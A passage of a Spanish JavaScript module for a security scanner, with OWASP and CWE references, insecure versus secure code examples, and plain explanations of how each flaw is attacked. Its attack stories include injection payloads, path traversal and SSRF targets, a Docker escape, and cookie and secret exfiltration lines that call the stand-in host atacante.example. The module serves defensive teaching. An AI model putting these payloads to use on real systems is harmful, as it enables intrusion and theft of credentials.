// Explicaciones ampliadas de cada regla, en lenguaje sencillo:
//   plain   cómo lo aprovecharía un atacante, en una o dos frases sin jerga (en PLAIN)
//   attack  lo mismo con detalle técnico, para quien trabaja en seguridad (en STORY)
//   impact  qué podría pasar (en STORY)
//   code    ejemplos de código inseguro y seguro, por lenguaje (se elige el del archivo afectado)
//   refs    para saber más (CWE y guías de OWASP u oficiales)
// Las reglas parecidas comparten ataque e impacto; el ejemplo de código es propio de cada una.

import { lang } from './i18n.js';
import { STORY_EN, PLAIN_EN, DEFINE_EN, CHECK_EN, CWE_EN, LINK_EN, LANG_LABEL_EN, CODE_EN } from './en/explain.js';

const en = lang === 'en';
// En inglés: el nombre de la guía de OWASP sale de su URL, y el de la CWE es el oficial
const CS = (name, label) => ({ label: en ? `OWASP: ${name.replace(/_/g, ' ')} Cheat Sheet` : `OWASP: ${label}`, url: `https://cheatsheetseries.owasp.org/cheatsheets/${name}_Cheat_Sheet.html` });
const CWE = (n, name) => ({ label: `CWE-${n}: ${en ? CWE_EN[n] || name : name}`, url: `https://cwe.mitre.org/data/definitions/${n}.html` });
const LINK = (label, url) => ({ label: en ? LINK_EN[label] || label : label, url });

/** Quita la sangría común y las líneas vacías del principio y del final. */
function dedent(s) {
  const lines = String(s).replace(/^\n+|\s+$/g, '').split('\n');
  const pad = Math.min(...lines.filter((l) => l.trim()).map((l) => l.match(/^ */)[0].length));
  return lines.map((l) => l.slice(pad)).join('\n');
}
const ex = (lang, bad, good) => ({ lang, bad: dedent(bad), good: dedent(good) });

// ───── Referencias reutilizadas ─────
const R = {
  secrets: CS('Secrets_Management', 'gestión de secretos'),
  sqli: CS('SQL_Injection_Prevention', 'prevención de inyección SQL'),
  cmdi: CS('OS_Command_Injection_Defense', 'defensa contra inyección de comandos'),
  injection: CS('Injection_Prevention', 'prevención de inyecciones'),
  xss: CS('Cross_Site_Scripting_Prevention', 'prevención de XSS'),
  domxss: CS('DOM_based_XSS_Prevention', 'prevención de XSS en el DOM'),
  crypto: CS('Cryptographic_Storage', 'almacenamiento criptográfico'),
  passwords: CS('Password_Storage', 'almacenamiento de contraseñas'),
  tls: CS('Transport_Layer_Security', 'seguridad en el transporte (TLS)'),
  hsts: CS('HTTP_Strict_Transport_Security', 'HSTS'),
  ssrf: CS('Server_Side_Request_Forgery_Prevention', 'prevención de SSRF'),
  redirect: CS('Unvalidated_Redirects_and_Forwards', 'redirecciones no validadas'),
  csrf: CS('Cross-Site_Request_Forgery_Prevention', 'prevención de CSRF'),
  deser: CS('Deserialization', 'deserialización'),
  jwt: CS('JSON_Web_Token', 'JSON Web Tokens'),
  input: CS('Input_Validation', 'validación de entradas'),
  logging: CS('Logging', 'registros (logging)'),
  errors: CS('Error_Handling', 'gestión de errores'),
  docker: CS('Docker_Security', 'seguridad en Docker'),
  cicd: CS('CI_CD_Security', 'seguridad en CI/CD'),
  node: CS('Nodejs_Security', 'seguridad en Node.js'),
  headers: CS('HTTP_Headers', 'cabeceras HTTP de seguridad'),
  csp: CS('Content_Security_Policy', 'Content Security Policy'),
  thirdJs: CS('Third_Party_Javascript_Management', 'JavaScript de terceros'),
  massAssign: CS('Mass_Assignment', 'asignación masiva'),
  authz: CS('Authorization', 'autorización'),
  idor: CS('Insecure_Direct_Object_Reference_Prevention', 'referencias directas inseguras (IDOR)'),
  graphql: CS('GraphQL', 'GraphQL'),
  session: CS('Session_Management', 'gestión de sesiones'),
  authn: CS('Authentication', 'autenticación'),
  credStuffing: CS('Credential_Stuffing_Prevention', 'ataques de credenciales'),
  deps: CS('Vulnerable_Dependency_Management', 'dependencias vulnerables'),
  supply: CS('Software_Supply_Chain_Security', 'cadena de suministro de software'),
  npm: CS('NPM_Security', 'seguridad en npm'),
  mobile: CS('Mobile_Application_Security', 'seguridad en apps móviles'),
  iac: CS('Infrastructure_as_Code_Security', 'infraestructura como código'),
  nosql: CS('NoSQL_Security', 'seguridad en NoSQL'),
  dos: CS('Denial_of_Service', 'denegación de servicio'),
  rest: CS('REST_Security', 'seguridad en APIs REST'),
  django: CS('Django_Security', 'seguridad en Django'),
  laravel: CS('Laravel', 'seguridad en Laravel'),
  rails: CS('Ruby_on_Rails', 'seguridad en Ruby on Rails'),
  php: CS('PHP_Configuration', 'configuración de PHP'),
  java: CS('Java_Security', 'seguridad en Java'),
  keys: CS('Key_Management', 'gestión de claves'),
  disclosure: CS('Vulnerability_Disclosure', 'divulgación de vulnerabilidades'),
  network: CS('Network_Segmentation', 'segmentación de red'),
  masvs: LINK('OWASP MASVS (estándar de seguridad móvil)', 'https://mas.owasp.org/MASVS/'),
  androidNet: LINK('Android: configuración de seguridad de red', 'https://developer.android.com/privacy-and-security/security-config'),
  androidRisks: LINK('Android: riesgos de seguridad comunes', 'https://developer.android.com/privacy-and-security/risks'),
  appleAts: LINK('Apple: evitar conexiones de red inseguras', 'https://developer.apple.com/documentation/security/preventing-insecure-network-connections'),
  ghaHardening: LINK('GitHub: endurecer la seguridad de GitHub Actions', 'https://docs.github.com/en/actions/security-for-github-actions/security-guides/security-hardening-for-github-actions'),
  pwnRequest: LINK('GitHub Security Lab: «pwn requests» en Actions', 'https://securitylab.github.com/resources/github-actions-preventing-pwn-requests/'),
  sri: LINK('MDN: Subresource Integrity', 'https://developer.mozilla.org/en-US/docs/Web/Security/Subresource_Integrity'),
  firebase: LINK('Firebase: evitar reglas inseguras', 'https://firebase.google.com/docs/rules/insecure-rules'),
  redos: LINK('OWASP: ReDoS (denegación de servicio con expresiones regulares)', 'https://owasp.org/www-community/attacks/Regular_expression_Denial_of_Service_-_ReDoS'),
  pathTraversal: LINK('OWASP: Path Traversal', 'https://owasp.org/www-community/attacks/Path_Traversal'),
  codeInjection: LINK('OWASP: inyección de código', 'https://owasp.org/www-community/attacks/Code_Injection'),
  securityPolicy: LINK('GitHub: añadir una política de seguridad', 'https://docs.github.com/en/code-security/getting-started/adding-a-security-policy-to-your-repository'),
  dependabot: LINK('GitHub: configurar Dependabot', 'https://docs.github.com/en/code-security/dependabot/dependabot-version-updates/configuring-dependabot-version-updates'),
};

// ───── Bloques compartidos ─────
const SQLI = {
  refs: [CWE(89, 'inyección SQL'), R.sqli],
};
const CMDI = {
  refs: [CWE(78, 'inyección de comandos del sistema'), R.cmdi],
};
const XSS = {
  refs: [CWE(79, 'Cross-site Scripting (XSS)'), R.xss],
};
const PATH = {
  refs: [CWE(22, 'Path Traversal'), R.pathTraversal, R.input],
};
const DESER = {
  refs: [CWE(502, 'deserialización de datos no confiables'), R.deser],
};
const TLS_OFF = {
  refs: [CWE(295, 'validación incorrecta de certificados'), R.tls],
};
const CLEARTEXT = {
  refs: [CWE(319, 'transmisión de información sensible sin cifrar'), R.tls],
};
const MASS = {
  refs: [CWE(915, 'asignación masiva de atributos'), R.massAssign],
};
const BOLA = {
  refs: [CWE(639, 'autorización saltable mediante una clave controlada por el usuario'), R.idor, R.authz],
};
const DEBUG = {
  refs: [CWE(489, 'código de depuración activo'), R.errors],
};

// Inyección de comandos: mismos ejemplos para las reglas de cada lenguaje
const cmdJs = ex('js', `
  const { exec } = require('child_process');
  exec(\`ping -c 1 \${req.query.host}\`);
`, `
  const { execFile } = require('child_process');
  // Sin shell: el valor es un argumento, nunca una orden
  if (!/^[\\w.-]+$/.test(req.query.host)) return res.status(400).end();
  execFile('ping', ['-c', '1', req.query.host]);
`);
const cmdPy = ex('py', `
  subprocess.run(f"ping -c 1 {host}", shell=True)
`, `
  # Lista de argumentos y sin shell
  subprocess.run(["ping", "-c", "1", host], check=True)
`);
const cmdPhp = ex('php', `
  system("ping -c 1 " . $_GET["ip"]);
`, `
  $ip = filter_var($_GET["ip"] ?? "", FILTER_VALIDATE_IP);
  if ($ip === false) { http_response_code(400); exit; }
  system("ping -c 1 " . escapeshellarg($ip));
`);
const xssPhp = ex('php', `
  <p>Hola, <?= $_GET["name"] ?></p>
`, `
  <p>Hola, <?= htmlspecialchars($_GET["name"] ?? "", ENT_QUOTES, "UTF-8") ?></p>
`);
const sqlPhp = ex('php', `
  $r = mysqli_query($conn, "SELECT * FROM users WHERE id = " . $_GET["id"]);
`, `
  $stmt = $pdo->prepare("SELECT * FROM users WHERE id = ?");
  $stmt->execute([(int) ($_GET["id"] ?? 0)]);
  $user = $stmt->fetch();
`);

// ───── Historias: cómo lo aprovecharía un atacante y qué podría pasar ─────
// Nombran el concepto técnico, cuentan un caso concreto y, como mucho, citan una entrada corta entre «»;
// el código completo está en el ejemplo de «Saber más».

const S_LEAK = 'Hay bots que leen en tiempo real los commits públicos de GitHub y reconocen las claves por su formato, como el prefijo «AKIA» de AWS, «ghp_» de GitHub o «sk_live_» de Stripe. Una clave expuesta se prueba en minutos (por ejemplo, con «aws sts get-caller-identity») y se usa desde la infraestructura del atacante, sin tocar tu servidor. Borrar la línea no basta: sigue en el historial de Git, en los forks y en los clones.';
const S_SQLI = {
  attack: 'Requisito: un parámetro que llegue sin filtrar al texto de la consulta. En un campo numérico como «id», enviar «1 OR 1=1» hace que la condición sea siempre cierta y devuelve todas las filas; con «UNION SELECT» se leen otras tablas, y en un login, «\' OR \'1\'=\'1\' --» se salta la comprobación de la contraseña. Si la respuesta no muestra datos, se extraen igualmente con técnicas a ciegas (por tiempo o por error). Herramientas como sqlmap lo automatizan.',
  impact: 'Un atacante podría llevarse una copia de toda la base de datos (nombres, correos, contraseñas cifradas, direcciones), modificar o borrar información, o entrar como cualquier usuario, incluido el administrador.',
};
const S_CMDI = {
  attack: 'Requisito: un valor externo que llegue al comando como texto. Los metacaracteres de la shell («;», «|», «&&», «$( )», «`») encadenan órdenes: si una función hace ping a la IP que escribe el usuario, «8.8.8.8; cat /etc/passwd» ejecuta las dos. Aunque la salida no se muestre, se confirma con un retardo («; sleep 10») o una petición a un servidor del atacante, y lo habitual es abrir una shell inversa para controlar la máquina.',
  impact: 'Un atacante podría hacer en el servidor todo lo que puede hacer la aplicación: leer las claves y contraseñas guardadas, instalar programas maliciosos, usar la máquina para atacar a otros o borrarlo todo.',
};
const S_XSS = {
  attack: 'Requisito: un dato controlable que llegue al HTML sin escapar. Si se refleja desde la URL (XSS reflejado), basta con enviar a la víctima un enlace con «"><img src=x onerror=…>» en el parámetro; si se guarda, como un comentario (XSS almacenado), se ejecuta en el navegador de cada persona que lo vea. El código corre en el origen de tu web: lee las cookies que no sean HttpOnly, hace peticiones con la sesión de la víctima y puede cambiar la página.',
  impact: 'Un atacante podría robar la sesión de quien vea la página y entrar en su cuenta sin conocer la contraseña, actuar en su nombre (cambiar su correo, enviar mensajes, comprar) o mostrarle un formulario de acceso falso dentro de la propia web.',
};
const S_PATH = {
  attack: 'Requisito: que la ruta se construya con un dato de la petición sin normalizarla. Secuencias como «../../.env» o «..%2f..%2fetc/passwd» suben de carpeta hasta salir de la permitida; una ruta absoluta («/etc/passwd») funciona también si se une con path.join() o os.path.join(), porque descartan lo anterior. Los objetivos habituales son .env, config.php, las claves SSH y /proc/self/environ.',
  impact: 'Un atacante podría leer archivos internos del servidor: la configuración con las contraseñas de la base de datos, claves de servicios en la nube o el propio código de la aplicación, y utilizarlos para llegar más lejos.',
};
const S_DESER = {
  attack: 'Requisito: que los datos que se deserializan vengan de fuera (una cookie, un archivo subido, un mensaje de una cola). El atacante prepara una carga con objetos cuyo código se ejecuta al reconstruirlos: en Python, un __reduce__ que llama a os.system; en Java, cadenas de clases (gadget chains) de librerías habituales, generadas con ysoserial; en PHP, métodos mágicos como __wakeup o __destruct. El código se ejecuta durante la deserialización, antes de que la aplicación pueda validar nada.',
  impact: 'Basta un archivo manipulado para tomar el control del servidor, con los mismos permisos que la aplicación, y acceder a sus datos, claves y contraseñas.',
};
const S_TLS_OFF = {
  attack: 'Es un ataque de intermediario (man-in-the-middle). Requisito: estar en el camino de la conexión, por ejemplo en la misma wifi (con ARP spoofing) o controlando el DNS. El atacante presenta un certificado propio, que la aplicación acepta porque no lo verifica, y con herramientas como mitmproxy descifra, lee y modifica todo el tráfico antes de reenviarlo al servidor real.',
  impact: 'Un atacante en la misma red podría leer contraseñas, sesiones y datos personales, e incluso modificar las respuestas que recibe la aplicación sin que nadie lo detecte.',
};
const S_CLEAR = {
  attack: 'Requisito: estar en el camino de la conexión (la misma wifi, el router, el proveedor). El tráfico HTTP se lee en claro con Wireshark y se modifica al vuelo con mitmproxy o bettercap: capturar cookies y contraseñas, o inyectar un script en las respuestas. Aunque la web ofrezca HTTPS, sin HSTS la primera petición en HTTP permite rebajar la conexión (SSL stripping).',
  impact: 'Se podrían robar contraseñas, sesiones y datos personales, o modificar el contenido que ven los usuarios.',
};
const S_MASS = {
  attack: 'El atacante repite una petición legítima, como la de «Editar perfil», añadiendo campos que el formulario no envía pero que existen en el modelo: «"role": "admin"», «"isAdmin": true», «"balance": 99999» o «"ownerId": …». Los nombres se deducen de las respuestas de la API, de la documentación o probando los habituales. Si el código guarda el objeto entero, esos campos también se escriben.',
  impact: 'Un usuario sin privilegios podría convertirse en administrador o modificar datos que no debería poder tocar, como su saldo, el precio de un pedido o el propietario de un recurso.',
};
const S_BOLA = {
  attack: 'Es una autorización rota a nivel de objeto (BOLA, también llamada IDOR). Con su propia sesión, el atacante cambia el identificador de la petición, «/orders/1042» por 1041, 1040…, y recibe registros de otros usuarios. Con un script (o el Intruder de Burp Suite) recorre todos los identificadores en minutos. Los UUID lo dificultan, pero no lo impiden si aparecen en otras respuestas.',
  impact: 'Un atacante podría ver los datos de todos los usuarios (pedidos, facturas, mensajes, documentos) y, si esa misma ruta permite modificar o borrar, también alterarlos.',
};
const S_DEBUG = {
  attack: 'Basta con provocar un error a propósito: un parámetro con un tipo inesperado, una comilla en un campo o una ruta que no existe. La página de error muestra la traza (archivos, líneas, versiones de las librerías), a veces la consulta SQL que ha fallado y, en algunos frameworks, las variables de entorno. Con las versiones se buscan fallos conocidos (CVE) y con las rutas se afinan otros ataques.',
  impact: 'Un atacante obtendría un mapa de cómo está construida la aplicación y, si el error muestra claves o contraseñas, acceso directo.',
};
const S_FILE = 'No hace falta ninguna técnica: basta con clonar el repositorio, o cualquiera de sus forks, y abrir el archivo. Herramientas como trufflehog o gitleaks recorren además todo el historial de Git, así que un archivo borrado en el último commit sigue siendo accesible en los anteriores.';

const STORY = {
  // Secretos
  'secret-aws': { attack: S_LEAK, impact: 'Un atacante podría encender servidores a cargo de la cuenta, por ejemplo para minar criptomonedas, con facturas de miles de euros en una sola noche; leer o borrar los archivos y bases de datos alojados en AWS y, si la clave tiene muchos permisos, hacerse con la cuenta entera.' },
  'secret-github': { attack: S_LEAK, impact: 'Un atacante podría leer los repositorios privados, borrarlos o, lo más grave, añadir código malicioso a los proyectos, que llegaría a todas las personas que los utilizan.' },
  'secret-stripe': { attack: S_LEAK, impact: 'Un atacante podría hacer cobros, devoluciones y transferencias desde la cuenta, y consultar los datos de los clientes y de sus pagos.' },
  'secret-ai': { attack: S_LEAK, impact: 'Terceros podrían utilizar la cuenta para sus propios proyectos, con la factura a cargo del propietario. También podrían agotar el límite de uso y dejar la aplicación sin servicio.' },
  'secret-slack': { attack: S_LEAK, impact: 'Un atacante podría leer conversaciones y archivos privados del espacio de trabajo o enviar mensajes en nombre del bot. Un mensaje falso que parece venir de dentro de la empresa es un engaño muy convincente.' },
  'secret-google': {
    attack: 'Las claves de Google (prefijo «AIza») suelen ir en el código del cliente, así que se pueden extraer de la web o de la app aunque el repositorio sea privado. Sin restricciones de referer HTTP, de app o de API, la clave funciona desde cualquier origen: basta con llamar a la API con «?key=AIza…» para gastar tu cuota o, si tiene acceso a datos, leerlos.',
    impact: 'Un atacante podría usarla desde su propia web o servidor y consumir la cuota del proyecto, con cargos en Google Cloud por servicios como Maps o Translate. Si la clave da acceso a datos, también podría consultarlos.',
  },
  'secret-private-key': { attack: S_LEAK, impact: 'Un atacante podría hacerse pasar por la web, entrar en los servidores que aceptan esa clave o firmar programas y documentos en nombre de su propietario.' },
  'secret-db-url': { attack: S_LEAK, impact: 'Si la base de datos es accesible desde Internet, un atacante podría entrar directamente, sin pasar por la aplicación, y leer, modificar o borrar todos los datos.' },
  'secret-hardcoded': { attack: S_LEAK, impact: 'Quien la vea podrá entrar en el servicio que protege y, si esa contraseña se utiliza también en otros sitios, en ellos también.' },
  'secret-jwt': {
    attack: 'Un JWT es un token al portador (bearer): el servidor da acceso a quien lo presente. Basta con copiarlo y enviarlo en la cabecera «Authorization: Bearer …». Además, se puede decodificar sin conocer la clave de firma (por ejemplo, en jwt.io) para ver el usuario («sub»), los permisos y la fecha de caducidad («exp»).',
    impact: 'Un atacante podría entrar en la cuenta de ese usuario sin conocer su contraseña. Si es de un administrador o de una cuenta de servicio, tendría también sus permisos.',
  },
  'secret-entropy': { attack: S_LEAK, impact: 'Si es una clave o una contraseña real, quien la copie podrá utilizar el servicio al que pertenece en nombre de su propietario. Si resulta ser un dato público o de pruebas, no hay problema.' },

  // Inyección
  'inj-eval': {
    attack: 'Requisito: que algún dato externo llegue a eval(). En Node.js, una entrada como «require("child_process").execSync("id")» ejecuta comandos en el servidor; en el navegador, «fetch("//atacante.example/?c="+document.cookie)» envía las cookies de la víctima. Filtrar la entrada con listas de palabras prohibidas no funciona: hay demasiadas formas de escribir el mismo código.',
    impact: 'En el servidor, permitiría leer, modificar o borrar datos, o instalar programas. En el navegador, permitiría robar la sesión de los usuarios.',
  },
  'inj-new-function': {
    attack: 'Requisito: que el cuerpo de la función se construya con datos externos (un parámetro, una plantilla guardada, una configuración). Basta con cerrar la expresión y añadir otra, por ejemplo «0);fetch("//atacante.example/"+document.cookie);(0», para ejecutar código arbitrario con los privilegios de la aplicación.',
    impact: 'En el navegador, permitiría robar la sesión de los usuarios o actuar en su nombre. En el servidor, podría dar el control de la máquina.',
  },
  'inj-sql-template': S_SQLI, 'inj-sql-concat': S_SQLI, 'inj-sql-python': S_SQLI, 'inj-sql-php': S_SQLI, 'inj-sql-php-concat': S_SQLI, 'inj-sql-php-interp': S_SQLI,
  'inj-cmd-js': S_CMDI, 'inj-cmd-py-shell': S_CMDI, 'inj-cmd-py-os': S_CMDI, 'inj-cmd-php': S_CMDI, 'inj-cmd-php-var': S_CMDI, 'inj-cmd-java': S_CMDI, 'inj-cmd-go': S_CMDI,
  'inj-nosql': {
    attack: 'Requisito: que un campo de la petición llegue a la consulta sin comprobar su tipo. Enviando JSON, o «password[$ne]=x» en un formulario, un campo pasa de ser un texto a ser un objeto con operadores: «{"user": "admin", "password": {"$ne": null}}» cumple la condición sin conocer la contraseña. Con «$regex» se extraen valores letra a letra, y con «$where» algunas versiones ejecutan JavaScript en la base de datos.',
    impact: 'Un atacante podría iniciar sesión como cualquier usuario, incluido el administrador, sin conocer su contraseña, o saltarse otros filtros para ver datos a los que no debería acceder.',
  },
  'inj-regex-user': {
    attack: 'Patrones con cuantificadores anidados, como «(a+)+$», obligan al motor de retroceso a probar un número exponencial de combinaciones cuando el texto casi coincide («aaaa…aaa!»). En Node.js el bucle de eventos es de un solo hilo, así que una sola petición bloquea todas las demás durante segundos o minutos.',
    impact: 'Con unas pocas peticiones, la aplicación dejaría de responder para todos los usuarios. No se roban datos, pero el servicio se interrumpe.',
  },
  'inj-gha-script': {
    attack: 'GitHub sustituye las expresiones «${{ github.event.issue.title }}» en el texto del script antes de que lo ejecute la shell. Un título como «x"; curl -d @$GITHUB_ENV https://atacante.example #» cierra la cadena y añade una orden. En un repositorio público basta con abrir una issue para que el flujo se dispare.',
    impact: 'Un atacante podría robar los secretos del repositorio (claves de despliegue, de la nube o para publicar paquetes) y, si el flujo tiene permisos de escritura, modificar el código o publicar versiones falsas.',
  },

  // S_XSS
  'xss-php-interp': S_XSS, 'xss-php-echo': S_XSS, 'xss-innerhtml': S_XSS, 'xss-insertadjacent': S_XSS, 'xss-react': S_XSS, 'xss-vue': S_XSS,
  'xss-document-write': S_XSS, 'xss-angular-bypass': S_XSS, 'xss-template-safe': S_XSS, 'xss-ruby': S_XSS,

  // Control de acceso
  'ac-path-traversal-js': S_PATH, 'ac-path-traversal-py': S_PATH,
  'ac-php-include': {
    attack: '«?page=../../../../etc/passwd» lee archivos del sistema, y «php://filter/convert.base64-encode/resource=config.php» devuelve el código fuente en vez de ejecutarlo. Para ejecutar código, se escribe PHP en un archivo que el servidor guarde (un registro de accesos o una imagen subida con código dentro) y luego se incluye; con allow_url_include activo, basta con una URL del atacante (inclusión remota o RFI).',
    impact: 'Un atacante podría leer el código y la configuración de la web, contraseñas incluidas, y ejecutar sus propias instrucciones en el servidor.',
  },
  'ac-php-include-var': {
    attack: 'Requisito: que el valor de la variable dependa de algo externo (un parámetro, una cookie, un dato guardado). Con «../» se recorre el sistema de archivos (LFI); con wrappers como «php://filter/convert.base64-encode/resource=config.php» se lee el código fuente, y si allow_url_include está activo, una URL remota carga código del atacante (RFI).',
    impact: 'Según el archivo que consiga cargar, un atacante podría leer archivos internos, contraseñas incluidas, o ejecutar su propio código en el servidor.',
  },
  'ac-ssrf': {
    attack: 'El objetivo típico es el servicio de metadatos de la nube, en «http://169.254.169.254/latest/meta-data/»: en AWS, la ruta «iam/security-credentials/» devuelve credenciales temporales (si no se exige IMDSv2). También sirven «http://localhost:puerto/» para paneles internos y otros esquemas como «file://» o «gopher://». Los filtros por nombre se saltan con redirecciones, IP en decimal («2130706433») o DNS que resuelve a una IP interna (DNS rebinding).',
    impact: 'Un atacante podría obtener las credenciales de la cuenta en la nube o entrar en paneles y bases de datos internas no expuestas a Internet, utilizando el servidor como puerta de entrada.',
  },
  'ac-open-redirect': {
    attack: 'Un enlace como «https://tuweb.com/login?next=https://tuweb-login.example» pasa los filtros de correo y la revisión de la víctima, porque empieza por tu dominio. Las comprobaciones débiles se saltan con «//atacante.example», «https://tuweb.com@atacante.example» o «/\\atacante.example». En OAuth, si la redirect_uri permite una redirección abierta, el código de autorización acaba en el servidor del atacante.',
    impact: 'Es una herramienta muy eficaz para el phishing, porque el engaño utiliza el dominio legítimo. En algunos sistemas de inicio de sesión también puede servir para robar códigos de acceso.',
  },
  'ac-csrf-disabled': {
    attack: 'El navegador adjunta las cookies de tu web a las peticiones dirigidas a ella, aunque las inicie otra página. El atacante publica una página con un formulario oculto que apunta a «https://tuweb.com/cuenta/email» y que un script envía al cargarse, y cualquier usuario con la sesión abierta que la visite cambia su email sin saberlo. El atributo «SameSite=Lax» en la cookie mitiga los POST entre sitios, pero no las peticiones GET que cambian datos.',
    impact: 'Un atacante podría cambiar el correo o la contraseña de los usuarios y hacerse con sus cuentas, o realizar en su nombre cualquier acción que permita la web: compras, transferencias o cambios de configuración.',
  },
  'ac-firebase-open': {
    attack: 'La configuración del cliente (apiKey, projectId, databaseURL) es pública y se extrae de la web o de la app. Con reglas como «allow read, write: if true» basta una petición directa, sin la app: «https://<proyecto>.firebaseio.com/.json» devuelve la Realtime Database entera, y la API REST de Firestore permite listar y escribir colecciones. Hay escáneres que buscan proyectos así de forma masiva.',
    impact: 'Un atacante podría descargar los datos de todos los usuarios, modificarlos o borrar la base de datos entera.',
  },
  'ac-public-bucket': {
    attack: 'Los nombres de los buckets suelen deducirse del dominio o aparecer en el código de la web («miapp-backups», «miapp-uploads»). Con lectura pública, «https://<bucket>.s3.amazonaws.com/» lista su contenido sin credenciales; con escritura pública, «aws s3 cp --no-sign-request» sube o sustituye archivos. Herramientas como bucket-finder o GrayhatWarfare indexan buckets abiertos.',
    impact: 'Podrían filtrarse documentos, copias de seguridad o datos personales. Si además se permite escribir, un atacante podría sustituir archivos, por ejemplo el código que carga la web.',
  },
  'ac-chmod-777': {
    attack: 'Requisito: un acceso al servidor con cualquier usuario sin privilegios, por ejemplo a través de otro servicio vulnerable. El atacante modifica un script o un binario escribible por todos que ejecute otro usuario con más privilegios (un cron de root, el propio servicio de la aplicación) y consigue escalar privilegios. En carpetas de subida con 777 y ejecución activa, también puede dejar un archivo que el servidor web ejecute.',
    impact: 'Un acceso limitado al servidor podría convertirse en el control de la aplicación o de la máquina, y cualquiera con una cuenta en ella podría modificar la configuración o los datos.',
  },
  'ac-gha-permissions': {
    attack: 'Con «permissions: write-all» (o los permisos por defecto amplios en repositorios antiguos), el GITHUB_TOKEN puede subir commits, crear versiones y cambiar issues y configuración. Si una acción de terceros o una dependencia instalada en el flujo está comprometida, lee el token del entorno o de .git/config y lo usa durante la ejecución para subir código sin revisión.',
    impact: 'Un atacante podría introducir una puerta trasera en el código o en los paquetes publicados, o borrar y modificar información del repositorio.',
  },

  // Configuración
  'cfg-cors-any': {
    attack: 'La política del mismo origen impide que una web lea las respuestas de otra, y CORS define las excepciones. Si el servidor refleja cualquier origen en Access-Control-Allow-Origin junto con «Access-Control-Allow-Credentials: true», la página del atacante hace «fetch("https://api.tuweb.com/me", {credentials: "include"})» desde el navegador de la víctima y lee la respuesta con su sesión. Con «*» el navegador no envía cookies, pero sí expone lo que dependa de la red, como servicios internos.',
    impact: 'Una web ajena podría leer los datos de los usuarios (perfil, mensajes, pedidos) y actuar en su nombre, con solo que la visiten.',
  },
  'cfg-cors-default': {
    attack: 'La función «cors()» sin opciones responde «Access-Control-Allow-Origin: *». El navegador no envía cookies con «*», así que el riesgo depende de cómo se autentica la API: si lo hace por la red (una intranet o una IP permitida) o por cabeceras que añade otra pieza, una web externa puede leer esas respuestas a través del navegador de un usuario que esté dentro.',
    impact: 'Los datos de la API quedarían al alcance de webs de terceros. En una API pública puede ser el comportamiento deseado.',
  },
  'cfg-flask-debug': {
    attack: 'Con «debug=True», Werkzeug muestra una consola interactiva en cada página de error y en «/console». Está protegida por un PIN, pero se calcula a partir de datos del servidor (usuario, ruta de la aplicación, dirección MAC, machine-id) que a menudo se pueden leer con otro fallo, como un path traversal. Con la consola, el código Python se ejecuta con los permisos de la aplicación.',
    impact: 'Un atacante podría ejecutar cualquier cosa en el servidor: leer la base de datos, robar claves o instalar programas.',
  },
  'cfg-debug-true': S_DEBUG,
  'cfg-allowed-hosts': {
    attack: 'El atacante pide recuperar la contraseña de la víctima con «Host: atacante.example»; Django construye el enlace del email con ese dominio y la víctima recibe un correo auténtico, enviado por tu servidor, con un enlace a la web del atacante. Si lo pulsa, el token de recuperación llega al atacante, que lo usa en tu web para cambiar la contraseña. La misma cabecera puede envenenar cachés que la incluyan en la respuesta.',
    impact: 'Un atacante puede conseguir que el propio servidor envíe a un usuario un correo legítimo con un enlace a su web. Si el usuario lo abre, el atacante se queda con su cuenta.',
  },
  'cfg-cookie-insecure': {
    attack: 'Cada atributo cierra una vía distinta. Sin HttpOnly, un XSS lee la cookie con «document.cookie» y la envía fuera; sin Secure, la cookie viaja en cualquier petición HTTP y se captura en una red compartida; sin SameSite, el navegador la adjunta a peticiones iniciadas desde otras webs, lo que abre la puerta al CSRF. Con la cookie, el atacante la pone en su navegador y entra con la sesión de la víctima.',
    impact: 'Con la cookie de otra persona, un atacante entraría directamente en su cuenta, sin necesidad de conocer su contraseña.',
  },
  'cfg-dir-listing': {
    attack: 'Herramientas como gobuster o ffuf prueban miles de nombres de carpeta habituales (/backup, /uploads, /old, /.git) y en cada una el servidor devuelve un índice con todo su contenido. Es frecuente encontrar volcados .sql, archivos .zip con el código o .bak con la configuración.',
    impact: 'Se podrían descargar copias de la base de datos, configuraciones o documentos internos.',
  },
  'cfg-docker-privileged': {
    attack: 'Con --privileged el contenedor tiene todas las capacidades del kernel y acceso a los dispositivos del host. Tras ejecutar código dentro (por cualquier fallo de la aplicación), escapar es trivial: montar el disco del host («mount /dev/sda1 /mnt») y escribir en él, o usar el truco de release_agent de cgroups para ejecutar órdenes en el host como root.',
    impact: 'Quien comprometa la aplicación del contenedor tendría el control total de la máquina, incluidos los demás contenedores y servicios que se ejecutan en ella.',
  },
  'cfg-open-ssh': {
    attack: 'Escáneres como masscan o los de Shodan recorren todo Internet en horas buscando puertos como 22 (SSH), 3389 (RDP), 3306, 5432 o 27017 (bases de datos). En cuanto aparece uno, empiezan los intentos de contraseñas habituales o filtradas (fuerza bruta y credential stuffing) y los exploits de versiones con fallos conocidos.',
    impact: 'Si un atacante acierta una contraseña o el servicio tiene un fallo conocido, entraría en el servidor o en la base de datos. Aunque no lo consiga, el servicio recibirá intentos constantes.',
  },
  'cfg-php-errors': S_DEBUG,

  // Criptografía
  'crypto-tls-off': S_TLS_OFF,
  'crypto-weak-hash': {
    attack: 'Para contraseñas: con la tabla de usuarios filtrada, hashcat en una sola GPU prueba decenas de miles de millones de MD5 por segundo, con diccionarios y reglas, y las contraseñas habituales aparecen además en tablas precalculadas si no hay sal. Para integridad: en MD5 se generan colisiones en segundos y en SHA-1 ya hay colisiones con prefijo elegido (SHAttered), así que se pueden fabricar dos archivos distintos con el mismo hash.',
    impact: 'Si se filtra la base de datos, se recuperarían en poco tiempo la mayoría de las contraseñas de los usuarios, que a menudo reutilizan en otros sitios. Si se usan para comprobar archivos, se podría hacer pasar uno manipulado por el original.',
  },
  'crypto-weak-cipher': {
    attack: 'DES tiene una clave de 56 bits que se rompe por fuerza bruta con hardware al alcance de cualquiera, y RC4 tiene sesgos estadísticos que permiten recuperar texto cifrado repetido. En modo ECB, bloques iguales producen el mismo cifrado, así que se ven patrones y se pueden reordenar o sustituir bloques sin conocer la clave. Ninguno de los dos autentica los datos, así que una modificación no se detecta.',
    impact: 'Los datos que se consideraban protegidos podrían leerse, o modificarse sin que se detecte.',
  },
  'crypto-weak-random': {
    attack: 'Math.random(), random de Python o rand() de PHP son generadores pseudoaleatorios no criptográficos: a partir de unas cuantas salidas se reconstruye su estado interno (hay herramientas para el xorshift128+ de V8 o el Mersenne Twister de Python) y se calculan los siguientes valores. El atacante pide varios tokens para su cuenta, deduce el estado y predice el token de recuperación que se enviará a la víctima.',
